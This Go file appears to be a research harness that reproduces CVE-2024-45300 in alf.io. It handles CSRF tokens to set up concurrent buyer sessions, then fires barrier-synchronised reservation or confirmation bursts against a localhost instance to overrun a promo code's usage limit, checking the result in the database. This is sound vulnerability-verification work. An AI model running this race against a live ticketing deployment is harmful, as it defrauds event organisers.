// Phase 1 spike harness (hand-written, NOT the Invarik engine).
//
// Target: alf.io CVE-2024-45300 — promo code max_usage overrun under concurrent reservations.
// Per trial:
//  1. Fixture: create a fresh promo code with max_usage=1 (SQL).
//  2. Warm up N independent buyers (own session + CSRF token each), outside the timed window.
//  3. Barrier: release all N POST /reserve-tickets at once, each using the same promo code.
//  4. Invariant (SQL, mirrors the upstream fix's promocode_count_all view):
//     tickets in non-cancelled reservations using the code <= max_usage.
//
// Verdict per run: VIOLATED if any trial broke the invariant, else NO_VIOLATION_FOUND (N trials).
package main

import (
	"context"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"strings"
	"sync"
	"time"

	"github.com/jackc/pgx/v5"
)

type buyerResult struct {
	Status   int           `json:"status"`
	Success  bool          `json:"success"`
	Reserved string        `json:"reservation_id,omitempty"`
	SentAt   time.Duration `json:"sent_offset_ns"`
	Err      string        `json:"error,omitempty"`
}

type trialResult struct {
	Trial         int           `json:"trial"`
	PromoCode     string        `json:"promo_code"`
	MaxUsage      int           `json:"max_usage"`
	HTTPSuccesses int           `json:"http_successes"`
	TicketsUsed   int           `json:"tickets_using_code"`
	Violated      bool          `json:"violated"`
	Unverified    bool          `json:"unverified"`
	SendSpread    time.Duration `json:"send_spread_ns"`
	Buyers        []buyerResult `json:"buyers"`
}

type buyer struct {
	client        *http.Client
	xsrf          string
	reservationID string
}

func (b *buyer) post(url, body string) buyerResult {
	req, _ := http.NewRequest(http.MethodPost, url, strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	// HttpSessionCsrfTokenRepository's default header is X-CSRF-TOKEN (the cookie is named XSRF-TOKEN).
	req.Header.Set("X-CSRF-TOKEN", b.xsrf)
	resp, err := b.client.Do(req)
	if err != nil {
		return buyerResult{Err: err.Error()}
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	var parsed struct {
		Value   json.RawMessage `json:"value"`
		Success bool            `json:"success"`
	}
	_ = json.Unmarshal(raw, &parsed)
	r := buyerResult{Status: resp.StatusCode, Success: parsed.Success}
	var s string
	if json.Unmarshal(parsed.Value, &s) == nil {
		r.Reserved = s
	}
	if !parsed.Success || resp.StatusCode != 200 {
		r.Err = strings.TrimSpace(string(raw))
		if len(r.Err) > 200 {
			r.Err = r.Err[:200]
		}
	}
	return r
}

// validate submits the contact/attendee form, moving the reservation to the overview step.
func (b *buyer) validate(base string, ticketUUIDs []string) buyerResult {
	tickets := map[string]map[string]string{}
	for _, u := range ticketUUIDs {
		tickets[u] = map[string]string{"firstName": "Buy", "lastName": "Er", "email": "buyer@example.test"}
	}
	body, _ := json.Marshal(map[string]any{"email": "buyer@example.test", "firstName": "Buy", "lastName": "Er",
		"billingAddress": "x", "tickets": tickets})
	return b.post(base+"/api/v2/public/reservation/"+b.reservationID+"/validate-to-overview?lang=en", string(body))
}

// confirm submits the overview with offline (bank transfer) payment: this is where the
// pre-fix code checks the promo usage (serialized tx, counting only *other confirmed* reservations).
func (b *buyer) confirm(base string) buyerResult {
	r := b.post(base+"/api/v2/public/reservation/"+b.reservationID+"?lang=en",
		`{"paymentProxy":"OFFLINE","selectedPaymentMethod":"BANK_TRANSFER","termAndConditionsAccepted":true,"privacyPolicyAccepted":true}`)
	r.Reserved = b.reservationID
	return r
}

func newBuyer(base, slug string) (*buyer, error) {
	jar, _ := cookiejar.New(nil)
	c := &http.Client{Jar: jar, Timeout: 30 * time.Second,
		Transport: &http.Transport{MaxIdleConnsPerHost: 4}}
	// alf.io quirks: in 2.0-M4 the first GET's XSRF cookie is not the session-stored token (the second one is);
	// in 2.0-M5 the token is sent as an XSRF-TOKEN response header instead of a cookie.
	// In 2.0-M5 the public event GET does not create a session; /api/v2/info does (the SPA calls it first).
	if resp, err := c.Get(base + "/api/v2/info"); err == nil {
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
	}
	headerToken := ""
	for i := 0; i < 2; i++ {
		resp, err := c.Get(base + "/api/v2/public/event/" + slug)
		if err != nil {
			return nil, err
		}
		if h := resp.Header.Get("XSRF-TOKEN"); h != "" {
			headerToken = h
		}
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
	}
	if headerToken != "" {
		return &buyer{client: c, xsrf: headerToken}, nil
	}
	u, _ := url.Parse(base)
	for _, ck := range jar.Cookies(u) {
		if ck.Name == "XSRF-TOKEN" {
			return &buyer{client: c, xsrf: ck.Value}, nil
		}
	}
	return nil, fmt.Errorf("no XSRF-TOKEN cookie")
}

func (b *buyer) reserve(base, slug string, categoryID, qty int, code string) buyerResult {
	body := fmt.Sprintf(`{"reservation":[{"ticketCategoryId":%d,"quantity":%d}],"promoCode":%q}`, categoryID, qty, code)
	req, _ := http.NewRequest(http.MethodPost, base+"/api/v2/public/event/"+slug+"/reserve-tickets?lang=en", strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	// HttpSessionCsrfTokenRepository's default header is X-CSRF-TOKEN (the cookie is named XSRF-TOKEN).
	req.Header.Set("X-CSRF-TOKEN", b.xsrf)
	resp, err := b.client.Do(req)
	if err != nil {
		return buyerResult{Err: err.Error()}
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	var parsed struct {
		Value   string `json:"value"`
		Success bool   `json:"success"`
	}
	_ = json.Unmarshal(raw, &parsed)
	r := buyerResult{Status: resp.StatusCode, Success: parsed.Success, Reserved: parsed.Value}
	if !parsed.Success && resp.StatusCode != 200 {
		r.Err = strings.TrimSpace(string(raw))
		if len(r.Err) > 160 {
			r.Err = r.Err[:160]
		}
	}
	return r
}

func main() {
	base := flag.String("base", "http://localhost:8080", "alf.io base URL")
	dsn := flag.String("db", "postgres://alfio:alfio@localhost:55432/alfio_prefix", "Postgres DSN")
	slug := flag.String("event", "spike-event", "event slug")
	n := flag.Int("n", 5, "concurrent buyers per trial")
	trials := flag.Int("trials", 20, "number of trials")
	qty := flag.Int("qty", 1, "tickets per buyer")
	label := flag.String("label", "prefix", "label for output file")
	sequential := flag.Bool("sequential", false, "control: send requests one after another (no concurrency)")
	stage := flag.String("stage", "reserve", "attacked step: reserve (burst reserve-tickets) | confirm (burst payment confirmation)")
	flag.Parse()

	ctx := context.Background()
	db, err := pgx.Connect(ctx, *dsn)
	must(err)
	defer db.Close(ctx)

	var eventID, orgID, categoryID int
	must(db.QueryRow(ctx, `select e.id, e.org_id, tc.id from event e join ticket_category tc on tc.event_id = e.id
		where e.short_name = $1 order by tc.id limit 1`, *slug).Scan(&eventID, &orgID, &categoryID))

	ticketKeySQL := `select uuid from ticket where tickets_reservation_id = $1`
	var hasPublicUUID bool
	must(db.QueryRow(ctx, `select exists(select 1 from information_schema.columns
		where table_name = 'ticket' and column_name = 'public_uuid')`).Scan(&hasPublicUUID))
	if hasPublicUUID {
		ticketKeySQL = `select public_uuid::text from ticket where tickets_reservation_id = $1`
	}

	runID := fmt.Sprintf("%06d", time.Now().UnixMilli()%1000000)
	var results []trialResult
	violations, unverified := 0, 0

	// Invariant queries. "reserve": any non-cancelled reservation counts (what the upstream fix enforces).
	// "confirm": only confirmed/paid statuses count (the business rule: discounted sales <= max_usage).
	invariantSQL := map[string]string{
		"reserve": `select pc.max_usage, count(t.id) from promo_code pc
			left join tickets_reservation tr on tr.promo_code_id_fk = pc.id and tr.status <> 'CANCELLED'
			left join ticket t on t.tickets_reservation_id = tr.id
			where pc.promo_code = $1 group by pc.max_usage`,
		"confirm": `select pc.max_usage, count(t.id) from promo_code pc
			left join tickets_reservation tr on tr.promo_code_id_fk = pc.id
			     and tr.status in ('OFFLINE_PAYMENT','DEFERRED_OFFLINE_PAYMENT','COMPLETE','STUCK')
			left join ticket t on t.tickets_reservation_id = tr.id
			where pc.promo_code = $1 group by pc.max_usage`,
	}[*stage]
	if invariantSQL == "" {
		must(fmt.Errorf("unknown stage %q", *stage))
	}

	for t := 1; t <= *trials; t++ {
		code := fmt.Sprintf("T%s%02d%s", runID, t, strings.ToUpper((*label)[:1]))
		_, err := db.Exec(ctx, `insert into promo_code(promo_code, event_id_fk, valid_from, valid_to, discount_amount,
			discount_type, organization_id_fk, max_usage, code_type)
			values ($1, $2, now() - interval '1 day', now() + interval '20 days', 50, 'PERCENTAGE', $3, 1, 'DISCOUNT')`,
			code, eventID, orgID)
		must(err)

		all := make([]*buyer, *n)
		for i := range all {
			all[i], err = newBuyer(*base, *slug)
			must(err)
		}

		// Choose the attacked action. For "confirm", each buyer first reserves + fills the contact form
		// (sequentially, outside the window); only buyers holding a reservation take part in the burst.
		buyers := all
		var action func(b *buyer) buyerResult
		switch *stage {
		case "reserve":
			action = func(b *buyer) buyerResult { return b.reserve(*base, *slug, categoryID, *qty, code) }
		case "confirm":
			buyers = nil
			for _, b := range all {
				r := b.reserve(*base, *slug, categoryID, *qty, code)
				if !r.Success {
					continue
				}
				b.reservationID = r.Reserved
				var uuids []string
				// 2.0-M5 keys tickets by public_uuid in the contact form; 2.0-M4 by uuid.
				rows, err := db.Query(ctx, ticketKeySQL, r.Reserved)
				must(err)
				for rows.Next() {
					var u string
					must(rows.Scan(&u))
					uuids = append(uuids, u)
				}
				rows.Close()
				if v := b.validate(*base, uuids); v.Success {
					buyers = append(buyers, b)
				}
			}
			action = func(b *buyer) buyerResult { return b.confirm(*base) }
		}

		res := make([]buyerResult, len(buyers))
		var t0 time.Time
		if *sequential {
			t0 = time.Now()
			for i, b := range buyers {
				sent := time.Since(t0)
				res[i] = action(b)
				res[i].SentAt = sent
			}
		} else {
			start := make(chan struct{})
			var ready, done sync.WaitGroup
			for i, b := range buyers {
				ready.Add(1)
				done.Add(1)
				go func(i int, b *buyer) {
					defer done.Done()
					ready.Done()
					<-start
					sent := time.Since(t0)
					res[i] = action(b)
					res[i].SentAt = sent
				}(i, b)
			}
			ready.Wait()
			t0 = time.Now()
			close(start) // barrier release
			done.Wait()
		}

		var maxUsage, used int
		must(db.QueryRow(ctx, invariantSQL, code).Scan(&maxUsage, &used))

		tr := trialResult{Trial: t, PromoCode: code, MaxUsage: maxUsage, TicketsUsed: used, Buyers: res}
		var minS, maxS time.Duration = 1 << 62, 0
		for _, r := range res {
			if r.Success {
				tr.HTTPSuccesses++
			}
			minS, maxS = min(minS, r.SentAt), max(maxS, r.SentAt)
		}
		if len(res) == 0 {
			minS = 0
		}
		tr.SendSpread = maxS - minS
		tr.Violated = used > maxUsage
		// Sanity guard against false greens: if not a single attacked request succeeded, the trial
		// did not exercise the code path and proves nothing.
		tr.Unverified = !tr.Violated && tr.HTTPSuccesses == 0
		status := "ok"
		switch {
		case tr.Violated:
			violations++
			status = "VIOLATED"
		case tr.Unverified:
			unverified++
			status = "UNVERIFIED (no attacked request succeeded)"
		}
		results = append(results, tr)
		fmt.Printf("trial %2d  code=%s  attackers=%d  http_success=%d  tickets_counted=%d  max_usage=%d  spread=%s  %s\n",
			t, code, len(buyers), tr.HTTPSuccesses, used, maxUsage, tr.SendSpread.Round(time.Microsecond), status)
	}

	mode := "concurrent"
	if *sequential {
		mode = "sequential"
	}
	fmt.Println(strings.Repeat("-", 100))
	switch {
	case violations > 0:
		fmt.Printf("VERDICT [%s, stage=%s, %s]: VIOLATED — promo usage limit exceeded in %d/%d trials (n=%d buyers)\n",
			*label, *stage, mode, violations, *trials, *n)
	case unverified == *trials:
		fmt.Printf("VERDICT [%s, stage=%s, %s]: UNVERIFIED — no trial exercised the code path\n", *label, *stage, mode)
	default:
		fmt.Printf("VERDICT [%s, stage=%s, %s]: NO_VIOLATION_FOUND (%d trials, %d unverified, n=%d buyers)\n",
			*label, *stage, mode, *trials, unverified, *n)
	}
	os.MkdirAll("results", 0o755)
	out, _ := json.MarshalIndent(map[string]any{"label": *label, "base": *base, "stage": *stage, "mode": mode, "n": *n,
		"trials": *trials, "violations": violations, "unverified": unverified, "results": results}, "", "  ")
	must(os.WriteFile(fmt.Sprintf("results/%s_%s.json", *label, runID), out, 0o644))
}

func verdict(v bool) string {
	if v {
		return "VIOLATED"
	}
	return "ok"
}

func must(err error) {
	if err != nil {
		fmt.Fprintln(os.Stderr, "fatal:", err)
		os.Exit(1)
	}
}
